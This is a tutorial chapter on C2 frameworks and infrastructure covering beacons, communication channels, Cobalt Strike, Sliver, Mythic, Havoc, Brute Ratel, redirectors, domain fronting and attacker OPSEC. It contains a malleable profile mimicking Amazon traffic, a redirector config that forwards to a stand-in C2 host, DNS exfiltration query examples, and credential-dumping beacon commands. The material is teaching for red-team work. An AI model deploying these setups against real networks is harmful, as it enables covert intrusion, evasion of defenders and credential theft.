# 19 - C2 Frameworks & Infrastructure

## What Is C2?

Command and Control (C2) is the communication channel between an attacker and compromised systems. The C2 server sends commands to implants (beacons/agents) running on victim machines, receives output, and manages the operation.

<div class="diagram"><div class="diagram-cap">C2 server fanning out to beacons</div><ul class="tree"><li><span class="t">C2 Server</span> <span class="d">attacker's control</span><ul><li><span class="t">Team server</span></li><li><span class="t">Listener(s)</span></li><li><span class="t">Operator GUI / CLI</span></li></ul></li></ul><div class="flow"><div class="node">Beacon<span class="ns">host 1</span></div><span class="arr">&#8594;</span><div class="node">Beacon<span class="ns">host 2</span></div><span class="arr">&#8594;</span><div class="node">Beacon<span class="ns">host 3</span></div><span class="arr">&#8594;</span><div class="node">Beacon<span class="ns">host 4</span></div></div><p style="font-size:12px;color:var(--faint);font-family:var(--mono);margin-top:6px">channels: HTTPS / DNS / SMB / …</p></div>

The C2 framework provides:
- Implant generation (compile beacons for target OS/arch)
- Listener management (what protocol/port to receive callbacks on)
- Task management (queue commands, receive results)
- Post-exploitation modules (credential dumping, lateral movement, pivoting)
- Logging and collaboration (multiple operators on one engagement)

## Beacon Architecture

A beacon (also called implant or agent) is the payload running on the victim. Its lifecycle:

<div class="diagram"><div class="diagram-cap">Beacon lifecycle</div><ol style="font-size:14px;color:var(--body);margin:0 0 0 1.2em;line-height:1.6"><li>Initial execution (loader, phishing, exploit)</li><li>Connect to C2 and register (hostname, user, OS, PID)</li><li>Enter the sleep loop:</li></ol><div class="highlight"><pre><span class="k">while</span> (true) {
    sleep(interval + jitter);
    check_in_to_c2();
    <span class="k">if</span> (tasks_available) {
        task   = receive_task();
        result = execute(task);
        send_result(result);
    }
}</pre></div><ol start="4" style="font-size:14px;color:var(--body);margin:10px 0 0 1.2em;line-height:1.6"><li>Operator queues commands in the C2 GUI</li><li>Beacon picks them up on the next check-in</li><li>Executes and returns output</li></ol></div>

### Sleep and Jitter

The beacon doesn't maintain a persistent connection - it checks in periodically:

```
Sleep interval: 60 seconds
Jitter: 25%

Check-in times: 60s, 47s, 72s, 55s, 63s, ...
```

**Jitter** randomizes the sleep interval so the traffic doesn't follow a perfectly regular pattern. Beaconing at exactly 60-second intervals is a telltale sign - jitter makes it look more like normal browsing.

**Interactive mode** (sleep 0): beacon maintains a persistent connection and responds immediately. Useful when you need real-time interaction (running a shell, debugging), but extremely noisy on the network.

### Staged vs Stageless

**Staged:**
```
Loader (tiny, ~4 KB) → connects to C2 → downloads full beacon (~300 KB) → executes
```
- Smaller initial payload (easier to deliver)
- Second stage download is a network indicator
- Stager shellcode is well-signatured

**Stageless:**
```
Full beacon (~300 KB) → connects to C2 → ready
```
- Larger payload (harder to deliver via some channels)
- No second download - one connection establishes the session
- Less network noise

## Communication Channels

### HTTP/HTTPS

The most common channel. Beacon makes HTTP requests that look like normal web traffic:

```
GET /updates/check?id=a3b2c1d0 HTTP/1.1
Host: cdn-assets.legit-looking-domain.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) ...
Cookie: session=<encrypted_beacon_data>

HTTP/1.1 200 OK
Content-Type: application/javascript
<encrypted_task_data_disguised_as_js>
```

The C2 data is embedded in HTTP headers, cookies, URI parameters, or the response body - disguised as normal web content.

**HTTPS** adds TLS encryption, preventing network inspection of the payload. The defender sees only the connection metadata (destination IP, SNI hostname, certificate info), not the content.

### DNS

Beacon encodes data in DNS queries. Extremely slow but very hard to block - every network needs DNS.

```
Check-in:
  Query: aGVsbG8.data.c2domain.com → TXT
  Response: TXT "dGFzazogcnVuIHdob2FtaQ=="

Data exfiltration:
  Query: chunk1.b64data.exfil.c2domain.com → A
  Query: chunk2.b64data.exfil.c2domain.com → A
  ...
```

Data is encoded in subdomain labels (max 63 chars each, 253 total). Output is returned in TXT, A, or AAAA records. Throughput is extremely limited (~30 KB/s at best).

**Detection:** High volume of DNS queries to a single domain, unusual subdomain lengths, TXT record queries.

### SMB Named Pipes

For internal pivoting - beacons communicate over SMB named pipes instead of going to the internet:

<div class="diagram"><div class="diagram-cap">SMB pivoting - beacons chained over named pipes</div><div class="flow down"><div class="node">Internet</div><span class="arr">&#9660;</span><div class="node hl">Edge Beacon<span class="ns">HTTP/S to C2</span></div><span class="arr">&#9660;</span><div class="node">SMB named pipe</div><span class="arr">&#9660;</span><div class="node">Internal Beacon 1 &middot; 2 &middot; 3<span class="ns">no direct internet</span></div></div></div>

Only the edge beacon needs internet access. Internal beacons communicate through the edge beacon via SMB. This reduces the network footprint - only one machine talks to the C2.

### TCP

Direct TCP connection between beacons (peer-to-peer). Similar use case to SMB but uses a raw TCP socket instead of named pipes. Less reliance on Windows SMB infrastructure.

### Other Channels

- **DoH (DNS over HTTPS)** - DNS queries wrapped in HTTPS, harder to inspect
- **WebSockets** - persistent connection disguised as web traffic
- **ICMP** - data in ICMP echo packets (very slow, rarely monitored)
- **Slack/Teams/Discord** - abuse legitimate services as C2 channels. Beacon posts to a channel, C2 reads it and responds. Traffic goes to trusted Microsoft/Slack domains.

## Cobalt Strike

The most widely used commercial C2 framework. Originally a legitimate red team tool, heavily abused by real threat actors.

### Architecture

<div class="diagram"><div class="diagram-cap">Cobalt Strike architecture</div><ul class="tree"><li><span class="t">Team Server (Linux)</span><ul><li><span class="t">Listeners</span> <span class="d">HTTP, HTTPS, DNS, SMB, TCP</span></li><li><span class="t">Beacon payloads</span> <span class="d">EXE, DLL, shellcode, PowerShell</span></li><li><span class="t">Post-exploitation modules</span></li><li><span class="t">Logging &amp; reporting</span></li></ul></li></ul><ul class="tree"><li><span class="t">Cobalt Strike Client (Java GUI)</span><ul><li><span class="t">Interact with beacons</span></li><li><span class="t">Visualise sessions</span></li><li><span class="t">Aggressor Script console</span></li><li><span class="t">Multiple operators &rarr; one team server</span></li></ul></li></ul></div>

### Malleable C2 Profiles

The defining feature. Profiles customize every aspect of beacon traffic to mimic legitimate applications:

```
# Example: make traffic look like Amazon browsing

http-get {
    set uri "/s/ref=nb_sb_noss_1/167-3294888-0262949/field-keywords=books";
    
    client {
        header "Accept" "*/*";
        header "Host" "www.amazon.com";
        
        metadata {
            base64;
            prepend "session-token=";
            header "Cookie";
        }
    }
    
    server {
        header "Server" "Server";
        header "x-amz-id-1" "THKUYEZKCKPGY5T42PZT";
        header "x-amz-id-2" "a21yZ2xrNDNtdGRsa212bGV3YW85amZuZW9ydG5rZmRuZ2t";
        
        output {
            base64;
            print;
        }
    }
}

http-post {
    set uri "/N4215/adj/amzn.us.sr.iss";
    
    client {
        header "Accept" "*/*";
        header "Content-Type" "text/xml";
        
        id {
            base64;
            prepend "s_";
            header "Cookie";
        }
        
        output {
            base64;
            print;
        }
    }
}
```

The profile controls:
- URIs used for check-in and task retrieval
- HTTP headers and their values
- How data is encoded (base64, XOR, prepend/append strings)
- Where data is placed (cookie, header, body, URI parameter)
- Server response format
- TLS certificate settings
- Process injection settings
- Post-exploitation behavior

### Beacon Object Files (BOFs)

Small compiled C programs that run inside the beacon process - no new process creation, no DLL loading:

```c
// Example BOF: run whoami without spawning a process
#include <windows.h>
#include "beacon.h"

void go(char *args, int alen) {
    DWORD size = 256;
    char username[256];
    GetUserNameA(username, &size);
    BeaconPrintf(CALLBACK_OUTPUT, "User: %s", username);
}
```

BOFs are powerful because:
- Execute in the beacon's memory (no process creation event)
- No DLL loading (no image load event)
- Very small
- Can call Windows APIs directly
- Harder for EDR to detect than fork&run (spawning sacrificial processes)

### Common Beacon Commands

```
shell whoami               - run command in cmd.exe (creates process)
run whoami                 - same as shell
execute-assembly Rubeus.exe - load and run .NET assembly in memory
inject <pid> <shellcode>   - inject shellcode into another process
spawn                      - spawn a new beacon
lateral psexec <target>    - move laterally via PsExec
dcsync <domain> <user>     - DCSync via beacon
hashdump                   - dump local SAM hashes
logonpasswords             - run Mimikatz sekurlsa::logonpasswords
keylogger                  - start keylogging
screenshot                 - capture screen
portscan                   - scan internal network
socks 1080                 - start SOCKS proxy through beacon
```

### Aggressor Script

Cobalt Strike's scripting language for automation:

```
# Automatically run Seatbelt on new beacons
on beacon_initial {
    bexecute_assembly($1, "/path/to/Seatbelt.exe", "all");
}
```

## Sliver

Open-source C2 written in Go. Modern alternative to Cobalt Strike.

```
Advantages over Cobalt Strike:
  - Free and open source
  - Cross-platform implants (Windows, Linux, macOS)
  - Multiplayer support
  - mTLS, WireGuard, HTTP/S, DNS communication
  - Procedural C2 over HTTP (randomized URLs - no static profile to signature)
  - Built-in armory (extension marketplace)
  - Active development
```

Sliver generates unique implants per target - no two beacons have the same binary, making signature-based detection harder.

### Key Features

```
Implant types:
  - Session mode (persistent connection)
  - Beacon mode (periodic check-in like Cobalt Strike)

Pivots:
  - TCP
  - Named pipes
  - WireGuard VPN

Built-in:
  - Execute-assembly (.NET in memory)
  - Sideload (DLL injection)
  - SOCKS5 proxy
  - Port forwarding
  - Armory (community extensions)
```

## Mythic

Open-source C2 with a modular agent architecture. Each agent is a separate project.

<div class="diagram"><div class="diagram-cap">Mythic architecture</div><ul class="tree"><li><span class="t">Mythic Server</span> <span class="d">Docker containers</span><ul><li><span class="t">Main server</span> <span class="d">Python</span></li><li><span class="t">Database</span> <span class="d">PostgreSQL</span></li><li><span class="t">Message broker</span> <span class="d">RabbitMQ</span></li><li><span class="t">Agents</span> <span class="d">separate containers</span><ul><li><span class="t">Apollo</span> <span class="d">C#, Windows</span></li><li><span class="t">Athena</span> <span class="d">C#, cross-platform</span></li><li><span class="t">Merlin</span> <span class="d">Go, cross-platform</span></li><li><span class="t">Poseidon</span> <span class="d">Go, macOS/Linux</span></li><li><span class="t">… community agents</span></li></ul></li><li><span class="t">C2 Profiles</span> <span class="d">separate containers</span><ul><li><span class="t">HTTP</span></li><li><span class="t">WebSocket</span></li><li><span class="t">… custom</span></li></ul></li></ul></li></ul></div>

Mythic's strength is modularity - agents and C2 profiles are independent. You can write a custom agent in any language and plug it in.

### Web UI

Mythic has a modern web interface (not a Java GUI like Cobalt Strike):
- Real-time callback tracking
- File browser on compromised hosts
- Process listing
- Task history with full I/O
- Credential storage
- MITRE ATT&CK mapping for operations

## Havoc

Open-source C2 written in C/C++ and Go, designed as a modern Cobalt Strike alternative.

```
Features:
  - Demon agent (C, Windows - focused on EDR evasion)
  - Sleep obfuscation (Ekko-style)
  - Indirect syscalls
  - Return address spoofing
  - Module stomping
  - BOF support
  - Token vault (manage stolen tokens)
  - .NET inline execution
  - SOCKS5 proxy
  - Qt5 GUI client
```

Havoc's Demon agent has evasion features built in that would require additional tooling in Cobalt Strike.

## Brute Ratel

Commercial C2 designed specifically for EDR evasion. It is marketed as a legitimate adversary simulation tool.

```
Key features:
  - Badger agent (C, Windows)
  - Syscall-based operation (no ntdll hooks triggered)
  - Stack spoofing
  - Sleep masking with encryption
  - ETW patching
  - AMSI bypass
  - Multiple C2 channels (HTTP/S, DNS, DoH, SMB, TCP)
  - Malleable profiles (called "C4 profiles")
  - LDAP sentinel (automated AD reconnaissance)
```

Brute Ratel (BRc4) gained notoriety when cracked copies were found being used by real threat actors, forcing the developer to implement license verification.

## C2 Infrastructure

### Redirectors

Never expose your C2 server directly. Use redirectors (proxies) between the victim and the C2:

<div class="diagram"><div class="diagram-cap">Redirectors hide the real C2</div><div class="flow"><div class="node">Victim</div><span class="arr">&#8594;</span><div class="node hl">Redirector<span class="ns">disposable proxy</span></div><span class="arr">&#8594;</span><div class="node">C2 Server</div></div><p style="font-size:13px;color:var(--muted);margin-top:8px">If the IR team traces the IP, they reach the redirector, not the C2. Burn it and spin up a new one.</p></div>

**Types:**
- **Dumb pipe** - simple port forwarding (`socat`, `iptables`, cloud load balancer)
- **Smart redirector** - Apache/Nginx with mod_rewrite rules that forward only C2 traffic and redirect everything else to a legitimate site

```apache
# Apache mod_rewrite as smart redirector
RewriteEngine On

# Only forward requests matching the C2 profile's URI
RewriteCond %{REQUEST_URI} ^/updates/check.*$
RewriteRule ^(.*)$ https://real-c2-server.com$1 [P]

# Everything else goes to a legitimate clone
RewriteRule ^(.*)$ https://www.microsoft.com$1 [P]
```

If an IR team or sandbox browses to the redirector, they see Microsoft's website. Only traffic matching the beacon profile reaches the C2.

### Domain Fronting

Abuse CDN infrastructure to hide C2 traffic behind trusted domains:

```
Beacon sends:
  TLS SNI: cdn.microsoft.com (or any domain on the same CDN)
  Host header: your-c2-domain.azureedge.net

Network inspection sees:
  Connection to cdn.microsoft.com (trusted!)

CDN routes based on Host header:
  → your-c2-domain.azureedge.net → your C2 server
```

The TLS connection is to a trusted domain (Microsoft, Amazon, Google), but the CDN routes the request to your C2 based on the HTTP Host header inside the encrypted TLS tunnel.

**Status:** Most major CDNs (CloudFront, Azure CDN) have mitigated this by requiring the SNI and Host header to match. Some still work with specific configurations or lesser-known CDNs.

### Domain Categorization

Register a domain and get it categorized as a legitimate category (healthcare, technology, finance) so web proxies allow traffic to it:

```
Steps:
  1. Register an expired/aged domain (domains with history are trusted more)
  2. Set up a legitimate-looking website
  3. Submit to categorization services (Bluecoat, McAfee, Palo Alto)
  4. Wait for categorization
  5. Use as C2 domain
```

**Expired domain hijacking:** Buy expired domains that previously hosted legitimate content. They already have categorization, reputation, and backlinks.

### HTTPS Certificates

Use legitimate HTTPS certificates for your C2 domains:

```bash
# Let's Encrypt (free, automated)
certbot certonly --standalone -d c2.yourdomain.com

# Use in Cobalt Strike
# listeners → HTTPS → configure certificate
```

Self-signed certificates are a red flag - legitimate sites use CA-signed certificates.

### DNS C2 Setup

```
1. Register a domain (c2domain.com)
2. Set NS records to point to your C2 server:
   c2domain.com NS → your-c2-server-ip
3. All DNS queries for *.c2domain.com now go to your server
4. Beacon encodes data in subdomain queries
5. C2 responds with data in DNS records
```

### Infrastructure Segregation

Separate your infrastructure by function:

<div class="diagram"><div class="diagram-cap">Separate infrastructure by function</div><ul class="tree"><li><span class="t">Short-haul C2 (HTTPS)</span> <span class="d">interactive ops &middot; higher discovery risk &middot; expendable</span></li><li><span class="t">Long-haul C2 (DNS)</span> <span class="d">low-and-slow persistence &middot; survives IR of the HTTP C2</span></li><li><span class="t">Staging server</span> <span class="d">hosts initial payloads &middot; separate from C2</span></li><li><span class="t">Redirectors</span> <span class="d">one per channel (HTTP, DNS) &middot; burned and replaced as needed</span></li></ul></div>

### Operational Security (OPSEC)

```
DO:
  ✓ Use redirectors - never expose C2 directly
  ✓ Use separate domains for staging and C2
  ✓ Use valid HTTPS certificates
  ✓ Categorize domains before use
  ✓ Match malleable profiles to the target environment
  ✓ Use jitter (never exact intervals)
  ✓ Kill beacons when done - don't leave them running
  ✓ Log everything for your report

DON'T:
  ✗ Reuse infrastructure across engagements
  ✗ Use default profiles (they're signatured)
  ✗ Use default ports (4444, 8080)
  ✗ Use self-signed certificates
  ✗ Connect to C2 from your personal IP
  ✗ Use sleep 0 (interactive) for extended periods
  ✗ Run noisy tools (nmap, BloodHound) without discussing with the client
```

---

## Key Takeaways

1. C2 frameworks manage implants via periodic check-ins - sleep + jitter determines the callback pattern
2. Cobalt Strike's malleable C2 profiles customize traffic to mimic legitimate applications - default profiles are signatured
3. BOFs execute in-process without creating new processes or loading DLLs - stealthier than fork&run
4. Sliver and Mythic are capable open-source alternatives with different architectural approaches
5. Redirectors protect C2 servers - only matching traffic is forwarded, everything else hits a decoy
6. Domain fronting hides C2 behind trusted CDN domains (partially mitigated on major CDNs)
7. Infrastructure segregation (short-haul, long-haul, staging) prevents total compromise when one channel is burned

---

[← Previous: 18 - AMSI & ETW Bypasses](18-amsi-etw-bypass.md) | [Next: 20 - Initial Access & Delivery →](20-initial-access.md)
